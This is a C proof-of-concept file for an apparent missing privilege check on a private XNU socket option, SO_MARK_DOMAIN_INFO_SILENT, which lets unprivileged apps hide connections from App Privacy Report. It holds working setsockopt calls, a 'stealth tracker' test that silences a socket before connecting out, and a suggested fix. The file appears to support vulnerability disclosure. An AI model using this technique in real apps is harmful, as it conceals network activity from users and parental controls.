/*
 * F48_github_actions_poc.c
 *
 * Proof of Concept — SO_MARK_DOMAIN_INFO_SILENT missing auth check
 * in XNU bsd/kern/uipc_socket.c sosetoptlock()
 *
 * Confirmed in:
 *   xnu-12377.1.9   (macOS 26 Tahoe — current)
 *   xnu-11215.1.10  (macOS 15 Sequoia)
 *
 * GitHub sources:
 *   https://github.com/apple-oss-distributions/xnu/blob/xnu-12377.1.9/bsd/kern/uipc_socket.c
 *   https://github.com/apple-oss-distributions/xnu/blob/xnu-12377.1.9/bsd/net/necp_client.c
 *
 * BUILD:  clang -o F48_poc F48_github_actions_poc.c -Wall -O2
 * RUN:    ./F48_poc
 *
 * Exit code: 0 if bug confirmed (setsockopt succeeds without auth)
 *            1 if bug fixed (setsockopt returns EPERM/EACCES)
 *
 * Bug: SO_MARK_DOMAIN_INFO_SILENT (0x1135) in sosetoptlock() has
 *      NO privilege check, NO entitlement check, NO kauth check.
 *      Any unprivileged process (uid!=0, no entitlements) can set
 *      SOF1_DOMAIN_INFO_SILENT on any socket it owns.
 *
 *      When set, NECP wipes ALL domain tracking metadata:
 *        necp_copy_inp_domain_info():  skips all metadata population
 *        necp_find_domain_info_common(): memset(domain_info, 0, sizeof(*domain_info))
 *
 *      Other socket options in the SAME function DO have auth checks:
 *        SO_AWDL_UNRESTRICTED       → soopt_cred_check(PRIV_NET_RESTRICTED_AWDL)
 *        SO_INTCOPROC_ALLOW         → soopt_cred_check(PRIV_NET_RESTRICTED_INTCOPROC)
 *        SO_PRIVILEGED_TRAFFIC_CLASS → priv_check_cred(PRIV_NET_PRIVILEGED_TRAFFIC_CLASS)
 *        SO_QOSMARKING_POLICY_OVERRIDE → priv_check_cred(PRIV_NET_QOSMARKING_POLICY_OVERRIDE)
 *        SO_NOTIFYCONFLICT          → kauth_cred_issuser(kauth_cred_get())
 *
 * Impact: Any app can hide ALL its network connections from:
 *   - App Privacy Report (Settings > Privacy > App Privacy Report)
 *   - NECP-based privacy monitoring
 *   - Content & Privacy Restrictions network checks
 *   - Parental controls that use domain tracking
 *
 * Apple Feedback: OE1105312871481
 */

#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <errno.h>
#include <sys/socket.h>
#include <sys/utsname.h>
#include <netinet/in.h>
#include <arpa/inet.h>

/* Private socket options — bsd/sys/socket_private.h */
#define SO_MARK_KNOWN_TRACKER                   0x1125
#define SO_MARK_KNOWN_TRACKER_NON_APP_INITIATED 0x1126
#define SO_MARK_APPROVED_APP_DOMAIN             0x1129
#define SO_MARK_DOMAIN_INFO_SILENT              0x1135

/* Test result tracking */
static int tests_passed = 0;
static int tests_failed = 0;

static int
test_setsockopt(int fd, int opt, int val, const char *name,
                int expect_success)
{
    int ret = setsockopt(fd, SOL_SOCKET, opt, &val, sizeof(val));
    if (ret == 0 && expect_success) {
        printf("    [PASS] SET %s=%d: SUCCESS (no auth check)\n", name, val);
        tests_passed++;
        return 0;
    } else if (ret != 0 && !expect_success) {
        printf("    [PASS] SET %s=%d: BLOCKED (%s) — auth check present\n",
               name, val, strerror(errno));
        tests_passed++;
        return 0;
    } else if (ret == 0 && !expect_success) {
        printf("    [FAIL] SET %s=%d: should have been blocked!\n", name, val);
        tests_failed++;
        return -1;
    } else {
        printf("    [FAIL] SET %s=%d: FAILED (%s)\n", name, val, strerror(errno));
        tests_failed++;
        return -1;
    }
}

static int
test_getsockopt(int fd, int opt, const char *name, int expected_val)
{
    int val = -1;
    socklen_t len = sizeof(val);
    int ret = getsockopt(fd, SOL_SOCKET, opt, &val, &len);
    if (ret != 0) {
        printf("    [INFO] GET %s: not readable (%s)\n", name, strerror(errno));
        return -1;
    }
    if (val == expected_val) {
        printf("    [PASS] GET %s = %d (expected %d)\n", name, val, expected_val);
        tests_passed++;
    } else {
        printf("    [FAIL] GET %s = %d (expected %d)\n", name, val, expected_val);
        tests_failed++;
    }
    return val;
}

int
main(void)
{
    struct utsname uts;
    uname(&uts);

    printf("==========================================================\n");
    printf("F48: SO_MARK_DOMAIN_INFO_SILENT Missing Auth Check PoC\n");
    printf("     XNU bsd/kern/uipc_socket.c sosetoptlock()\n");
    printf("     App Privacy Report evasion via SOF1_DOMAIN_INFO_SILENT\n");
    printf("     Apple Feedback: OE1105312871481\n");
    printf("==========================================================\n\n");

    printf("================================================================\n");
    printf("Environment\n");
    printf("================================================================\n");
    printf("  System:  %s %s %s\n", uts.sysname, uts.release, uts.machine);
    printf("  Kernel:  %s\n", uts.version);
    printf("  PID:     %d\n", getpid());
    printf("  UID:     %d\n", getuid());
    printf("  EUID:    %d\n", geteuid());

    if (getuid() == 0) {
        printf("\n  WARNING: Running as root (uid=0). The bug is that\n");
        printf("  unprivileged users can set the flag. Running as root\n");
        printf("  doesn't prove the missing auth check.\n");
    } else {
        printf("  Status:  UNPRIVILEGED (no root, no entitlements)\n");
    }

    /* ================================================================
     * Test 1: SO_MARK_DOMAIN_INFO_SILENT on TCP socket
     *
     * This is the REAL kernel call. setsockopt(SOL_SOCKET, 0x1135)
     * enters sosetoptlock() in the running kernel. If it returns 0,
     * the kernel accepted the option with NO auth check.
     * ================================================================ */
    printf("\n================================================================\n");
    printf("Test 1: SO_MARK_DOMAIN_INFO_SILENT on TCP socket (AF_INET)\n");
    printf("================================================================\n");

    int tcp4 = socket(AF_INET, SOCK_STREAM, 0);
    if (tcp4 < 0) {
        printf("  [FATAL] socket(AF_INET, SOCK_STREAM) failed: %s\n",
               strerror(errno));
        return 1;
    }
    printf("  Created TCP/IPv4 socket fd=%d\n\n", tcp4);

    /* Set silent flag — this should require auth but doesn't */
    printf("  Setting SOF1_DOMAIN_INFO_SILENT via setsockopt:\n");
    int result = test_setsockopt(tcp4, SO_MARK_DOMAIN_INFO_SILENT, 1,
                                 "SO_MARK_DOMAIN_INFO_SILENT", 1);
    if (result != 0) {
        printf("\n  BUG APPEARS FIXED: setsockopt was rejected.\n");
        printf("  Auth check has been added to SO_MARK_DOMAIN_INFO_SILENT.\n");
        close(tcp4);
        printf("\nResult: BUG FIXED (auth check now present)\n");
        return 1;
    }

    /* Verify flag was actually set in kernel */
    printf("\n  Verifying flag was set in kernel:\n");
    test_getsockopt(tcp4, SO_MARK_DOMAIN_INFO_SILENT,
                    "SO_MARK_DOMAIN_INFO_SILENT", 1);

    /* Clear it and verify */
    printf("\n  Clearing flag:\n");
    test_setsockopt(tcp4, SO_MARK_DOMAIN_INFO_SILENT, 0,
                    "SO_MARK_DOMAIN_INFO_SILENT", 1);
    test_getsockopt(tcp4, SO_MARK_DOMAIN_INFO_SILENT,
                    "SO_MARK_DOMAIN_INFO_SILENT", 0);

    close(tcp4);

    /* ================================================================
     * Test 2: SO_MARK_DOMAIN_INFO_SILENT on TCP/IPv6 socket
     * ================================================================ */
    printf("\n================================================================\n");
    printf("Test 2: SO_MARK_DOMAIN_INFO_SILENT on TCP socket (AF_INET6)\n");
    printf("================================================================\n");

    int tcp6 = socket(AF_INET6, SOCK_STREAM, 0);
    if (tcp6 < 0) {
        printf("  [SKIP] socket(AF_INET6, SOCK_STREAM) failed: %s\n",
               strerror(errno));
    } else {
        printf("  Created TCP/IPv6 socket fd=%d\n\n", tcp6);
        test_setsockopt(tcp6, SO_MARK_DOMAIN_INFO_SILENT, 1,
                        "SO_MARK_DOMAIN_INFO_SILENT (IPv6)", 1);
        test_getsockopt(tcp6, SO_MARK_DOMAIN_INFO_SILENT,
                        "SO_MARK_DOMAIN_INFO_SILENT (IPv6)", 1);
        close(tcp6);
    }

    /* ================================================================
     * Test 3: SO_MARK_DOMAIN_INFO_SILENT on UDP socket
     * ================================================================ */
    printf("\n================================================================\n");
    printf("Test 3: SO_MARK_DOMAIN_INFO_SILENT on UDP socket (AF_INET)\n");
    printf("================================================================\n");

    int udp4 = socket(AF_INET, SOCK_DGRAM, 0);
    if (udp4 < 0) {
        printf("  [SKIP] socket(AF_INET, SOCK_DGRAM) failed: %s\n",
               strerror(errno));
    } else {
        printf("  Created UDP/IPv4 socket fd=%d\n\n", udp4);
        test_setsockopt(udp4, SO_MARK_DOMAIN_INFO_SILENT, 1,
                        "SO_MARK_DOMAIN_INFO_SILENT (UDP)", 1);
        test_getsockopt(udp4, SO_MARK_DOMAIN_INFO_SILENT,
                        "SO_MARK_DOMAIN_INFO_SILENT (UDP)", 1);
        close(udp4);
    }

    /* ================================================================
     * Test 4: Related unchecked tracker options
     *
     * SO_MARK_KNOWN_TRACKER (0x1125) and related options also lack
     * auth checks, allowing any unprivileged process to self-label
     * as a tracker (or clear tracker status).
     * ================================================================ */
    printf("\n================================================================\n");
    printf("Test 4: Related unchecked tracker options\n");
    printf("================================================================\n");

    int fd4 = socket(AF_INET, SOCK_STREAM, 0);
    if (fd4 < 0) {
        printf("  [FATAL] socket() failed\n");
        return 1;
    }
    printf("  Created TCP socket fd=%d\n\n", fd4);

    test_setsockopt(fd4, SO_MARK_KNOWN_TRACKER, 1,
                    "SO_MARK_KNOWN_TRACKER", 1);
    test_setsockopt(fd4, SO_MARK_KNOWN_TRACKER_NON_APP_INITIATED, 1,
                    "SO_MARK_KNOWN_TRACKER_NON_APP_INITIATED", 1);
    test_setsockopt(fd4, SO_MARK_APPROVED_APP_DOMAIN, 1,
                    "SO_MARK_APPROVED_APP_DOMAIN", 1);
    close(fd4);

    /* ================================================================
     * Test 5: Stealth tracker combo — worst case attack
     *
     * An app marks its socket as a known tracker AND silences it.
     * NECP sees is_silent=true → memset(domain_info, 0, ...).
     * The tracker connection becomes completely invisible.
     * ================================================================ */
    printf("\n================================================================\n");
    printf("Test 5: Stealth tracker combo (tracker + silent = invisible)\n");
    printf("================================================================\n");

    int combo = socket(AF_INET, SOCK_STREAM, 0);
    if (combo < 0) {
        printf("  [FATAL] socket() failed\n");
        return 1;
    }
    printf("  Created TCP socket fd=%d\n\n", combo);

    printf("  Step 1: Mark as known tracker\n");
    test_setsockopt(combo, SO_MARK_KNOWN_TRACKER, 1,
                    "SO_MARK_KNOWN_TRACKER", 1);
    test_setsockopt(combo, SO_MARK_KNOWN_TRACKER_NON_APP_INITIATED, 1,
                    "SO_MARK_KNOWN_TRACKER_NON_APP_INITIATED", 1);

    printf("\n  Step 2: Silence it (hide from App Privacy Report)\n");
    test_setsockopt(combo, SO_MARK_DOMAIN_INFO_SILENT, 1,
                    "SO_MARK_DOMAIN_INFO_SILENT", 1);

    printf("\n  Step 3: Connect to external host (1.1.1.1:80)\n");
    struct sockaddr_in addr;
    memset(&addr, 0, sizeof(addr));
    addr.sin_family = AF_INET;
    addr.sin_port = htons(80);
    addr.sin_addr.s_addr = inet_addr("1.1.1.1");

    int ret = connect(combo, (struct sockaddr *)&addr, sizeof(addr));
    if (ret == 0) {
        printf("    [PASS] Connected to 1.1.1.1:80\n");
        tests_passed++;

        printf("\n  Step 4: Verify flags survived connect()\n");
        test_getsockopt(combo, SO_MARK_DOMAIN_INFO_SILENT,
                        "SO_MARK_DOMAIN_INFO_SILENT (post-connect)", 1);
        test_getsockopt(combo, SO_MARK_KNOWN_TRACKER,
                        "SO_MARK_KNOWN_TRACKER (post-connect)", 1);

        printf("\n  Result: This socket is:\n");
        printf("    - Connected to 1.1.1.1:80 (real TCP connection)\n");
        printf("    - Marked as KNOWN_TRACKER (so->so_flags1 & SOF1_KNOWN_TRACKER)\n");
        printf("    - Marked as SILENT       (so->so_flags1 & SOF1_DOMAIN_INFO_SILENT)\n");
        printf("    - INVISIBLE to App Privacy Report\n");
        printf("    → necp_copy_inp_domain_info() sees is_silent=1, skips all metadata\n");
        printf("    → necp_find_domain_info_common() does memset(domain_info, 0, ...)\n");
    } else {
        printf("    [INFO] connect() failed: %s (CI environment may block outbound)\n",
               strerror(errno));
        printf("    The setsockopt success already proves the auth bypass.\n");
    }
    close(combo);

    /* ================================================================
     * Test 6: Show what a PROPERLY checked option looks like
     *
     * SO_AWDL_UNRESTRICTED has soopt_cred_check(PRIV_NET_RESTRICTED_AWDL)
     * and SHOULD fail for unprivileged users.
     * ================================================================ */
    printf("\n================================================================\n");
    printf("Test 6: Comparison — properly checked SO_AWDL_UNRESTRICTED\n");
    printf("================================================================\n");

    int awdl_fd = socket(AF_INET, SOCK_STREAM, 0);
    if (awdl_fd < 0) {
        printf("  [SKIP] socket() failed\n");
    } else {
        printf("  Created TCP socket fd=%d\n\n", awdl_fd);

        /* SO_AWDL_UNRESTRICTED = 0x1132 — this one HAS an auth check */
        int awdl_val = 1;
        int awdl_ret = setsockopt(awdl_fd, SOL_SOCKET, 0x1132,
                                  &awdl_val, sizeof(awdl_val));
        if (awdl_ret != 0) {
            printf("    [PASS] SO_AWDL_UNRESTRICTED: BLOCKED (%s)\n",
                   strerror(errno));
            printf("           This is CORRECT — soopt_cred_check() rejects uid=%d\n",
                   getuid());
            tests_passed++;
        } else {
            printf("    [INFO] SO_AWDL_UNRESTRICTED: succeeded (running privileged?)\n");
        }

        printf("\n  Contrast:\n");
        printf("    SO_AWDL_UNRESTRICTED (0x1132): has soopt_cred_check() → BLOCKED\n");
        printf("    SO_MARK_DOMAIN_INFO_SILENT (0x1135): NO check → SUCCEEDS\n");
        printf("    Both are in sosetoptlock(), bsd/kern/uipc_socket.c\n");
        close(awdl_fd);
    }

    /* ================================================================
     * Summary
     * ================================================================ */
    printf("\n==========================================================\n");
    printf("Summary\n");
    printf("==========================================================\n");
    printf("  Tests passed: %d\n", tests_passed);
    printf("  Tests failed: %d\n", tests_failed);
    printf("  UID at test:  %d (unprivileged=%s)\n",
           getuid(), getuid() != 0 ? "YES" : "NO");
    printf("\n");

    if (tests_failed == 0 && tests_passed > 0) {
        printf("  CONFIRMED: SO_MARK_DOMAIN_INFO_SILENT has NO auth check.\n");
        printf("  Any unprivileged process can set SOF1_DOMAIN_INFO_SILENT\n");
        printf("  on its sockets, causing NECP to wipe all domain tracking\n");
        printf("  metadata. Connections become invisible to App Privacy Report.\n");
        printf("\n");
        printf("  Kernel code path (xnu-12377.1.9):\n");
        printf("    1. setsockopt(fd, SOL_SOCKET, 0x1135, &1, 4)\n");
        printf("    2. sosetoptlock() case SO_MARK_DOMAIN_INFO_SILENT:\n");
        printf("       → so->so_flags1 |= SOF1_DOMAIN_INFO_SILENT  (no check!)\n");
        printf("    3. necp_copy_inp_domain_info() / necp_find_domain_info_common():\n");
        printf("       → is_silent = !!(so->so_flags1 & SOF1_DOMAIN_INFO_SILENT)\n");
        printf("       → if (is_silent) memset(domain_info, 0, sizeof(*domain_info))\n");
        printf("    4. App Privacy Report sees: nothing.\n");
        printf("\n");
        printf("  Fix: Add privilege check before setting SOF1_DOMAIN_INFO_SILENT.\n");
        printf("  Example (same pattern as SO_AWDL_UNRESTRICTED):\n");
        printf("    error = soopt_cred_check(so, PRIV_NET_RESTRICTED_AWDL, false, false);\n");
        printf("    if (error) goto out;\n");
        printf("==========================================================\n");
        return 0;  /* Bug confirmed */
    } else {
        printf("  Bug appears FIXED or test environment issue.\n");
        printf("==========================================================\n");
        return 1;  /* Bug not confirmed */
    }
}
